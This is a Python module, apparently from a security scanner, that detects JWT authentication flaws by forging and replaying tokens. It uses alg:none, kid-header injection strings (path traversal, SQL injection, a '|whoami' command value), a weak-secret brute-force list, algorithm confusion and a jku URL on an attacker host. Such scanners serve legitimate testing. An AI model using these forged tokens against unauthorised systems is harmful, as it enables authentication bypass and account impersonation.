"""Technique-aware JWT security detection.

Unlike XSS/SQLi/SSTI which test one parameter at a time, JWT is a
scanner-wide check: one captured token is mutated per technique and the
mutated token is replayed against a protected sentinel endpoint. The
boundary therefore differs from the other detection modules:

    verify(token) -> VerifyResponse | None

where ``VerifyResponse`` exposes ``.status``, ``.body`` and whatever other
signal the caller wants to compare. The driver takes two baselines upfront:

    * ``valid_baseline``   -- the response the caller sees with the ORIGINAL,
                              legitimate token (usually 200 + user data).
    * ``invalid_baseline`` -- the response the caller sees with a GARBAGE
                              token (usually 401/403).

A mutated token is considered ACCEPTED when its response "looks like" the
valid-baseline AND does NOT look like the invalid-baseline. The marker-claim
tier is strongest: a randomised ``sub`` reflected verbatim in the response
cannot be faked by a stray 200 and proves the server authenticated the
attacker-chosen identity.

Techniques:

    ALG_NONE         -- header set to ``alg:"none"`` and signature stripped
                        (RFC 7519's own insecure default).
    KID_INJECTION    -- ``kid`` header carrying SQLi / path-traversal /
                        null-byte to steer key lookup (xxe.md "Key ID").
    WEAK_SECRET      -- HS256 sign with a dictionary of ~30 common secrets
                        ("secret", "password", "jwt", library defaults).
    ALG_CONFUSION    -- signed with HS256 using a *literal* RSA public-key
                        string as the HMAC secret. Any server that fetches a
                        public key for RS256 and then naively treats it as
                        an HMAC secret when ``alg`` is HS* will accept it.
                        Caller supplies the candidate public-key PEM.
    JKU_OOB          -- header ``jku`` points at an attacker JWKS URL.
                        Confirmation is out-of-band (``oob_hit(token)``).

Pure helpers are offline-testable; the driver orchestrates them over the
``verify`` boundary. No live HTTP, no external crypto library -- HMAC is
stdlib, "signatures" we cannot produce (RS256 without a key) are empty and
the server's acceptance of an *unsigned* RS-labelled token is its own bug.
"""

from __future__ import annotations

import base64
import hashlib
import hmac
import json
import re
import secrets as _secrets_mod
from dataclasses import dataclass, field
from enum import Enum
from typing import Any, Callable, Dict, Iterable, List, Optional, Tuple


# --------------------------------------------------------------------------- #
# Types
# --------------------------------------------------------------------------- #

class JWTTechnique(str, Enum):
    ALG_NONE = "alg-none"
    KID_INJECTION = "kid-injection"
    WEAK_SECRET = "weak-secret"
    ALG_CONFUSION = "alg-confusion"
    JKU_OOB = "jku-oob"


class JWTConfirmation(str, Enum):
    MARKER_REFLECTED = "marker-reflected"
    BASELINE_MATCH = "baseline-match"
    OOB = "oob"


@dataclass(frozen=True)
class VerifyResponse:
    """Normalised view of the server's reply to a replayed token."""
    status: int
    body: str


@dataclass(frozen=True)
class JWTFinding:
    technique: JWTTechnique
    confirmation: JWTConfirmation
    token: str
    confidence: int
    evidence: str
    secret: str = ""      # the recovered HS256 secret, when applicable


# --------------------------------------------------------------------------- #
# Base64url + JWT split/encode helpers (stdlib only)
# --------------------------------------------------------------------------- #

def _b64url_encode(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode("ascii")


def _b64url_decode(s: str) -> bytes:
    pad = "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s + pad)


def split_jwt(token: str) -> Optional[Tuple[Dict[str, Any], Dict[str, Any], str]]:
    """Return (header, payload, signature_b64) or None on parse failure."""
    parts = token.strip().split(".")
    if len(parts) != 3:
        return None
    try:
        header = json.loads(_b64url_decode(parts[0]))
        payload = json.loads(_b64url_decode(parts[1]))
    except Exception:
        return None
    return header, payload, parts[2]


def encode_jwt(header: Dict[str, Any], payload: Dict[str, Any],
               signature: bytes = b"") -> str:
    """Assemble ``header.payload.signature`` using base64url, deterministically."""
    h = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    p = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    s = _b64url_encode(signature)
    return f"{h}.{p}.{s}"


def _hs256_sign(header: Dict[str, Any], payload: Dict[str, Any],
                secret: str) -> str:
    """Produce a valid HS256-signed JWT with the given secret."""
    h = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    p = _b64url_encode(json.dumps(payload, separators=(",", ":")).encode())
    sig = hmac.new(secret.encode(), f"{h}.{p}".encode(), hashlib.sha256).digest()
    return f"{h}.{p}.{_b64url_encode(sig)}"


# --------------------------------------------------------------------------- #
# Default weak-secret dictionary. Intentionally small -- the whole point is
# that these specific strings are *common library defaults* and the brute
# force is cheap, not that we try to crack a strong secret.
# --------------------------------------------------------------------------- #
DEFAULT_WEAK_SECRETS = (
    "secret", "password", "jwt", "jwt-secret", "secretKey", "secret-key",
    "test", "demo", "admin", "changeme", "default", "example",
    "key", "privateKey", "private-key", "token", "api-secret",
    "my-secret", "your-256-bit-secret", "supersecret",
    "123456", "qwerty", "p@ssw0rd", "hunter2",
    "development", "dev", "staging", "production",
    "node-jsonwebtoken", "flask-jwt-extended", "express-jwt",
    "",  # empty-string secret — some libraries allow it
)


# --------------------------------------------------------------------------- #
# Mutation payload builders
# --------------------------------------------------------------------------- #

def _marker_payload(base_payload: Dict[str, Any], marker: str) -> Dict[str, Any]:
    """Return a copy of ``base_payload`` with the unique marker claim slotted
    into ``sub`` (falling back to ``user`` / ``email`` if the original token
    used those). A reflected marker in the body proves the server honoured
    this identity -- no FP possible."""
    out = dict(base_payload)
    for key in ("sub", "user", "username", "email", "name"):
        if key in out:
            out[key] = marker
            return out
    out["sub"] = marker
    return out


def mutate_alg_none(header: Dict[str, Any], payload: Dict[str, Any],
                    marker: str) -> List[str]:
    """``alg:"none"`` with the signature slot empty. Both ``none`` and the
    case variants ``None``/``NONE`` are emitted — some libraries lowercase
    before the match, others do a literal compare."""
    out = []
    for alg in ("none", "None", "NONE", "nOnE"):
        h = dict(header); h["alg"] = alg
        out.append(encode_jwt(h, _marker_payload(payload, marker), b""))
    return out


def mutate_kid_injection(header: Dict[str, Any], payload: Dict[str, Any],
                         marker: str) -> List[str]:
    """``kid`` header carrying SQLi/path-traversal/null-byte with a NULL
    HS256 signature (empty-string secret) so a library that joins the kid
    onto a filesystem path and reads it may land on an empty/predictable
    file (e.g. /dev/null)."""
    kids = [
        "../../../../dev/null",
        "../../../../../../../../../../dev/null",
        "' OR '1'='1",
        "' UNION SELECT NULL-- -",
        "'; SELECT NULL-- -",
        "/dev/null\x00",
        "|whoami",
    ]
    out = []
    for kid in kids:
        h = dict(header); h["alg"] = "HS256"; h["kid"] = kid
        out.append(_hs256_sign(h, _marker_payload(payload, marker), ""))
    return out


def mutate_weak_secret(header: Dict[str, Any], payload: Dict[str, Any],
                       marker: str,
                       secrets: Iterable[str] = DEFAULT_WEAK_SECRETS
                       ) -> List[Tuple[str, str]]:
    """Return (secret, token) pairs; the signing uses HS256 with each
    candidate so a server that validates HS256 will accept whichever
    secret it actually uses."""
    out = []
    h = dict(header); h["alg"] = "HS256"
    p = _marker_payload(payload, marker)
    for secret in secrets:
        out.append((secret, _hs256_sign(h, p, secret)))
    return out


def mutate_alg_confusion(header: Dict[str, Any], payload: Dict[str, Any],
                         marker: str, rsa_public_key_pem: str) -> str:
    """HS256 signed with the server's *public* RSA PEM used as the HMAC
    secret. A library that fetches a RS256 key and then verifies with the
    (attacker-chosen) ``alg:HS256`` using that same key as the HMAC secret
    accepts this token."""
    h = dict(header); h["alg"] = "HS256"; h.pop("kid", None)
    return _hs256_sign(h, _marker_payload(payload, marker), rsa_public_key_pem)


def mutate_jku_oob(header: Dict[str, Any], payload: Dict[str, Any],
                   marker: str, oob_host: str, oob_token: str) -> str:
    """``jku`` header pointing at an attacker JWKS URL. Signature is empty;
    we only need the server to FETCH the jku URL for the OOB callback to
    fire. If the server validates afterwards and rejects the empty sig the
    OOB has already proven jku was dereferenced."""
    url = f"http://{oob_host}/{oob_token}.jwks.json"
    h = dict(header); h["alg"] = "RS256"; h["jku"] = url
    return encode_jwt(h, _marker_payload(payload, marker), b"")


# --------------------------------------------------------------------------- #
# Confirmation
# --------------------------------------------------------------------------- #

def _shape_matches(a: VerifyResponse, b: VerifyResponse) -> bool:
    """Loose structural equality: same 2xx-ish status AND body length within
    15% (identical responses can differ on timestamps/csrf tokens)."""
    if (a.status // 100) != (b.status // 100):
        return False
    la, lb = len(a.body or ""), len(b.body or "")
    if la == 0 and lb == 0:
        return True
    return abs(la - lb) <= 0.15 * max(la, lb, 1)


def confirm_accepted(resp: Optional[VerifyResponse],
                     marker: str,
                     valid_baseline: Optional[VerifyResponse],
                     invalid_baseline: Optional[VerifyResponse],
                     ) -> Tuple[Optional[JWTConfirmation], str]:
    """Return (tier, evidence) if the response shows the mutated token was
    accepted; else (None, "")."""
    if resp is None:
        return None, ""
    # Tier 1: the marker claim is echoed in the body. This cannot be forged
    # from reflection of the TOKEN (the token carries the marker base64url-
    # encoded, not as plain text) so plain-text appearance is identity leak.
    if marker and marker in (resp.body or ""):
        return (JWTConfirmation.MARKER_REFLECTED,
                f"marker claim '{marker}' reflected in response body "
                f"(server authenticated the attacker-chosen identity)")
    # Tier 2: shape matches the valid-baseline AND differs from invalid-
    # baseline. Requires both references so a public 200 cannot confirm.
    if valid_baseline is not None and invalid_baseline is not None:
        if _shape_matches(resp, valid_baseline) and not _shape_matches(resp, invalid_baseline):
            return (JWTConfirmation.BASELINE_MATCH,
                    f"token accepted: response matches valid-baseline shape "
                    f"({resp.status}, {len(resp.body or '')} bytes) and "
                    f"differs from invalid-baseline")
    return None, ""


# --------------------------------------------------------------------------- #
# Driver
# --------------------------------------------------------------------------- #

def _random_marker() -> str:
    return "jwtprobe-" + _secrets_mod.token_hex(5)


def probe_and_confirm_jwt(
    verify: Callable[[str], Optional[VerifyResponse]],
    original_token: str,
    *,
    valid_baseline: Optional[VerifyResponse] = None,
    invalid_baseline: Optional[VerifyResponse] = None,
    rsa_public_key_pem: Optional[str] = None,
    oob_host: Optional[str] = None,
    oob_token: Optional[str] = None,
    oob_hit: Optional[Callable[[str], bool]] = None,
    weak_secrets: Iterable[str] = DEFAULT_WEAK_SECRETS,
) -> Optional[JWTFinding]:
    """Run the technique-typing JWT process against a ``verify`` boundary.

    Order: ALG_NONE, KID_INJECTION, WEAK_SECRET, ALG_CONFUSION, JKU_OOB.
    Returns the FIRST confirmed finding, else None. The caller supplies
    ``original_token`` (the token the server already accepts) which the
    driver decodes to recover the current header/payload structure.
    """
    split = split_jwt(original_token)
    if not split:
        return None
    header, payload, _sig = split
    marker = _random_marker()

    if valid_baseline is None:
        valid_baseline = verify(original_token)
    if invalid_baseline is None:
        invalid_baseline = verify("invalid.garbage.token")

    def _try(technique: JWTTechnique, token: str, *, secret: str = ""
             ) -> Optional[JWTFinding]:
        resp = verify(token)
        tier, evidence = confirm_accepted(resp, marker, valid_baseline, invalid_baseline)
        if tier is None:
            return None
        return JWTFinding(technique, tier, token,
                          95 if tier == JWTConfirmation.MARKER_REFLECTED else 80,
                          evidence, secret)

    # 1) ALG_NONE
    for tok in mutate_alg_none(header, payload, marker):
        f = _try(JWTTechnique.ALG_NONE, tok)
        if f:
            return f

    # 2) KID_INJECTION
    for tok in mutate_kid_injection(header, payload, marker):
        f = _try(JWTTechnique.KID_INJECTION, tok)
        if f:
            return f

    # 3) WEAK_SECRET
    for secret, tok in mutate_weak_secret(header, payload, marker, weak_secrets):
        f = _try(JWTTechnique.WEAK_SECRET, tok, secret=secret)
        if f:
            return f

    # 4) ALG_CONFUSION — needs the server's RS256 public key (fetched by the
    #    caller from /.well-known/jwks.json or the kid URL).
    if rsa_public_key_pem:
        tok = mutate_alg_confusion(header, payload, marker, rsa_public_key_pem)
        f = _try(JWTTechnique.ALG_CONFUSION, tok)
        if f:
            return f

    # 5) JKU_OOB — interactsh callback. oob_hit is False at probe time if the
    #    caller correlates asynchronously (same pattern as file_upload / xxe).
    if oob_host and oob_token and oob_hit is not None:
        tok = mutate_jku_oob(header, payload, marker, oob_host, oob_token)
        verify(tok)
        if oob_hit(oob_token):
            return JWTFinding(JWTTechnique.JKU_OOB, JWTConfirmation.OOB, tok,
                              90, f"jku OOB callback received (token {oob_token})",
                              "")
    return None
